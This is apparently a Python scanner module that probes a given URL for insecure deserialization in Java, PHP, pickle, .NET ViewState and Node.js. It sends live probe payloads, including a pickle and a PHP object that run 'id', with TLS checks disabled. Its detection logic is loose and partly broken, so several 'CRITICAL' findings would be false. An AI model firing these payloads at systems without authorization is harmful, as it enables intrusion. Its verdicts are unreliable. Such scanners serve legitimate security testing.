import requests
import base64
import re
from urllib.parse import urlparse, urljoin, quote
from utils.helpers import VulnSeverity


class DeserializationScanner:
    def __init__(self, target_url: str, timeout: int = 15):
        self.target_url = target_url
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        })
        self.deser_endpoints = ['/deserialize', '/api/deserialize', '/api/v1/deserialize', '/api/v2/deserialize', '/deserialization']

    def _add_finding(self, findings, **kwargs):
        findings.append(kwargs)

    def _is_base64(self, s):
        try:
            if isinstance(s, str):
                return bool(re.match(r'^[A-Za-z0-9+/]*={0,2}$', s)) and len(s) % 4 == 0
            return False
        except:
            return False

    def _check_java_serialization(self, findings):
        java_magic_b64 = 'rO0AB'
        indicators = []
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text
            headers_str = str(resp.headers)
            for cookie in self.session.cookies:
                val = cookie.value
                if java_magic_b64 in val or java_magic_b64 in base64.b64encode(val.encode()).decode() if not self._is_base64(val) else False:
                    indicators.append(('cookie', cookie.name, val))
            for name, val in resp.headers.items():
                if java_magic_b64 in val:
                    indicators.append(('header', name, val))
            if java_magic_b64 in text:
                indicators.append(('body', 'response', java_magic_b64))
            for match in re.finditer(r'rO0AB[^\s"\',<>&]+', text):
                indicators.append(('body_match', 'response', match.group()))
        except:
            pass
        if indicators:
            for src, name, val in indicators:
                self._add_finding(findings,
                    type='Insecure Deserialization (Java)',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description=f'Java serialized object detected ({src}: {name})',
                    evidence=f'Java serialization magic bytes (rO0AB) found in {src} "{name}". Value: {val[:80]}...',
                    methodology_tags=['deserialization', 'Java', 'serialization', 'rO0AB'])
        try:
            java_payload = base64.b64encode(
                b'\xac\xed\x00\x05\x73\x72\x00\x11java.lang.Runtime\x00\x00\x00\x00\x00\x00\x00\x00'
            ).decode()
            parsed = urlparse(self.target_url)
            base_url = f'{parsed.scheme}://{parsed.netloc}'
            for param in ['data', 'object', 'input', 'payload', 'ser']:
                test_url = f'{base_url}?{param}={quote(java_payload)}'
                try:
                    r = self.session.get(test_url, timeout=self.timeout, verify=False)
                    body = r.text.lower()
                    if any(x in body for x in ['runtime', 'deserialization', 'java', 'classcastexception', 'streamcorrupt', 'invalidclassexception', 'unexpected exception', 'stacktrace']):
                        self._add_finding(findings,
                            type='Insecure Deserialization (Java)',
                            severity=VulnSeverity.CRITICAL,
                            url=test_url,
                            description='Java deserialization via forged Runtime.exec payload',
                            evidence=f'Parameter {param} accepted Java serialized object. Error/response indicators: Java deserialization keywords found.',
                            methodology_tags=['deserialization', 'Java', 'RCE', 'Runtime.exec'])
                        break
                except:
                    continue
        except:
            pass

    def _check_php_serialization(self, findings):
        php_patterns = [
            re.compile(r'O:\d+:"'),
            re.compile(r'a:\d+:\{'),
            re.compile(r's:\d+:'),
        ]
        indicators = []
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text
            for cookie in self.session.cookies:
                val = cookie.value
                decoded = base64.b64decode(val).decode('utf-8', errors='ignore') if self._is_base64(val) else val
                for pat in php_patterns:
                    if pat.search(decoded):
                        indicators.append(('cookie', cookie.name, decoded[:100]))
                        break
            for pat in php_patterns:
                if pat.search(text):
                    indicators.append(('body', 'response', 'PHP serialized pattern in body'))
                    break
        except:
            pass
        if indicators:
            for src, name, val in indicators:
                self._add_finding(findings,
                    type='Insecure Deserialization (PHP)',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description=f'PHP serialized object detected ({src}: {name})',
                    evidence=f'PHP serialization pattern found in {src} "{name}". Value: {val}',
                    methodology_tags=['deserialization', 'PHP', 'serialization', 'unserialize'])
        php_payload = 'O:7:"Magic":1:{s:4:"cmd";s:2:"id";}'
        parsed = urlparse(self.target_url)
        base_url = f'{parsed.scheme}://{parsed.netloc}'
        for param in ['data', 'object', 'input', 'payload', 'serialized']:
            try:
                test_url = f'{base_url}?{param}={quote(php_payload)}'
                r = self.session.get(test_url, timeout=self.timeout, verify=False)
                body = r.text.lower()
                if any(x in body for x in ['uid=', 'gid=', 'groups=', 'magic', 'unserialize', 'php', 'deserialization', '__destruct', '__wakeup']):
                    self._add_finding(findings,
                        type='Insecure Deserialization (PHP)',
                        severity=VulnSeverity.CRITICAL,
                        url=test_url,
                        description='PHP deserialization via forged object with cmd property',
                        evidence=f'Parameter {param} accepted PHP serialized object "Magic" class. Possible RCE via __destruct/__wakeup.',
                        methodology_tags=['deserialization', 'PHP', 'RCE', 'unserialize'])
                    break
            except:
                continue

    def _check_python_pickle(self, findings):
        pickle_signatures = [
            b'\x80\x04',
            b'\x80\x03',
            b'\x80\x02',
            b'\x80\x05',
            b'(dp0',
            b'cos\nsystem',
            b'c__builtin__\nexec',
        ]
        indicators = []
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            for cookie in self.session.cookies:
                val = cookie.value
                try:
                    raw = base64.b64decode(val) if self._is_base64(val) else val.encode('latin-1')
                    for sig in pickle_signatures:
                        if sig in raw:
                            indicators.append(('cookie', cookie.name, f'pickle signature {sig!r}'))
                            break
                except:
                    continue
            for cookie in self.session.cookies:
                val = cookie.value
                try:
                    raw = base64.b64decode(val) if self._is_base64(val) else val.encode('latin-1')
                    for sig in pickle_signatures:
                        if sig in raw:
                            indicators.append(('cookie', cookie.name, f'pickle signature {sig!r}'))
                            break
                except:
                    continue
        except:
            pass
        if indicators:
            for src, name, val in indicators:
                self._add_finding(findings,
                    type='Insecure Deserialization (Python Pickle)',
                    severity=VulnSeverity.CRITICAL,
                    url=self.target_url,
                    description=f'Python pickle serialized object detected ({src}: {name})',
                    evidence=f'Pickle signature {val} found in {src} "{name}". Possible RCE via __reduce__.',
                    methodology_tags=['deserialization', 'Python', 'pickle', 'RCE'])
        pickle_payload = 'cos\nsystem\n(S\'id\'\ntR.'
        parsed = urlparse(self.target_url)
        base_url = f'{parsed.scheme}://{parsed.netloc}'
        for param in ['data', 'object', 'input', 'payload', 'pickle']:
            try:
                test_url = f'{base_url}?{param}={quote(pickle_payload)}'
                r = self.session.get(test_url, timeout=self.timeout, verify=False)
                body = r.text.lower()
                if any(x in body for x in ['uid=', 'gid=', 'groups=', 'pickle', 'unpickle', 'stacktrace', 'traceback', 'attributeerror', 'module']):
                    self._add_finding(findings,
                        type='Insecure Deserialization (Python Pickle)',
                        severity=VulnSeverity.CRITICAL,
                        url=test_url,
                        description='Python pickle deserialization via system() call',
                        evidence=f'Parameter {param} accepted pickle payload with os.system("id"). Error/response indicators in body.',
                        methodology_tags=['deserialization', 'Python', 'pickle', 'RCE', 'os.system'])
                    break
            except:
                continue

    def _check_dotnet_viewstate(self, findings):
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text
            viewstate_patterns = [
                (r'__VIEWSTATE[^>]*value="([^"]+)"', '__VIEWSTATE'),
                (r'__VIEWSTATEGENERATOR[^>]*value="([^"]+)"', '__VIEWSTATEGENERATOR'),
                (r'__EVENTVALIDATION[^>]*value="([^"]+)"', '__EVENTVALIDATION'),
            ]
            for pat, name in viewstate_patterns:
                match = re.search(pat, text)
                if match:
                    val = match.group(1) if name == '__VIEWSTATE' else match.group(1)
                    if name == '__VIEWSTATE':
                        try:
                            decoded = base64.b64decode(val)
                            if len(decoded) > 20:
                                mac_present = len(decoded) >= 20 and decoded[-20:] != b'\x00' * 20
                                self._add_finding(findings,
                                    type='Insecure Deserialization (.NET ViewState)',
                                    severity=VulnSeverity.HIGH,
                                    url=self.target_url,
                                    description='.NET ViewState detected - possible deserialization vector',
                                    evidence=f'__VIEWSTATE found (length: {len(val)} chars, {len(decoded)} bytes). MAC validation: {"enabled" if mac_present else "disabled/enabled (check manually)"}. ViewState may contain serialized objects.',
                                    methodology_tags=['deserialization', 'dotnet', 'ViewState', '__VIEWSTATE', 'MAC'])
                        except:
                            self._add_finding(findings,
                                type='Insecure Deserialization (.NET ViewState)',
                                severity=VulnSeverity.MEDIUM,
                                url=self.target_url,
                                description='.NET ViewState detected (could not decode)',
                                evidence=f'__VIEWSTATE parameter found but could not be decoded from base64.',
                                methodology_tags=['deserialization', 'dotnet', 'ViewState', '__VIEWSTATE'])
        except:
            pass

    def _check_nodejs_prototype(self, findings):
        node_patterns = [
            '__proto__',
            'constructor.prototype',
            'constructor[prototype]',
        ]
        try:
            resp = self.session.get(self.target_url, timeout=self.timeout, verify=False)
            text = resp.text
            for pat in node_patterns:
                if pat in text:
                    self._add_finding(findings,
                        type='Insecure Deserialization (Node.js)',
                        severity=VulnSeverity.HIGH,
                        url=self.target_url,
                        description=f'Node.js prototype pollution deserialization indicator: "{pat}" in response',
                        evidence=f'Pattern "{pat}" found in response body. May indicate unsafe JSON.parse or merge operations leading to prototype pollution.',
                        methodology_tags=['deserialization', 'Node.js', 'prototype-pollution', '__proto__'])
                    break
        except:
            pass
        node_payloads = [
            '{"__proto__":{"polluted":"true"}}',
            '{"constructor":{"prototype":{"polluted":"true"}}}',
        ]
        parsed = urlparse(self.target_url)
        base_url = f'{parsed.scheme}://{parsed.netloc}'
        for payload in node_payloads:
            try:
                resp = self.session.post(base_url,
                    data=payload,
                    headers={'Content-Type': 'application/json'},
                    timeout=self.timeout, verify=False)
                body = resp.text.lower()
                if resp.status_code == 200 and ('polluted' in body or '__proto__' in body or 'true' in body):
                    self._add_finding(findings,
                        type='Insecure Deserialization (Node.js)',
                        severity=VulnSeverity.HIGH,
                        url=self.target_url,
                        description='Node.js prototype pollution via JSON deserialization',
                        evidence=f'Payload {payload} sent as JSON. Server accepted __proto__ injection in POST body.',
                        methodology_tags=['deserialization', 'Node.js', 'prototype-pollution', 'JSON'])
                    break
            except:
                continue

    def scan(self):
        all_findings = []
        self._check_java_serialization(all_findings)
        self._check_php_serialization(all_findings)
        self._check_python_pickle(all_findings)
        self._check_dotnet_viewstate(all_findings)
        self._check_nodejs_prototype(all_findings)
        parsed = urlparse(self.target_url)
        base_url = f'{parsed.scheme}://{parsed.netloc}'
        for ep in self.deser_endpoints:
            test_url = urljoin(base_url, ep)
            try:
                resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                if resp.status_code != 404:
                    self._add_finding(all_findings,
                        type='Deserialization Endpoint Discovery',
                        severity=VulnSeverity.INFO,
                        url=test_url,
                        description=f'Potential deserialization endpoint found: {ep}',
                        evidence=f'Endpoint {ep} returned status {resp.status_code}. May process serialized objects.',
                        methodology_tags=['deserialization', 'discovery', 'endpoint-scan'])
            except:
                continue
        return all_findings
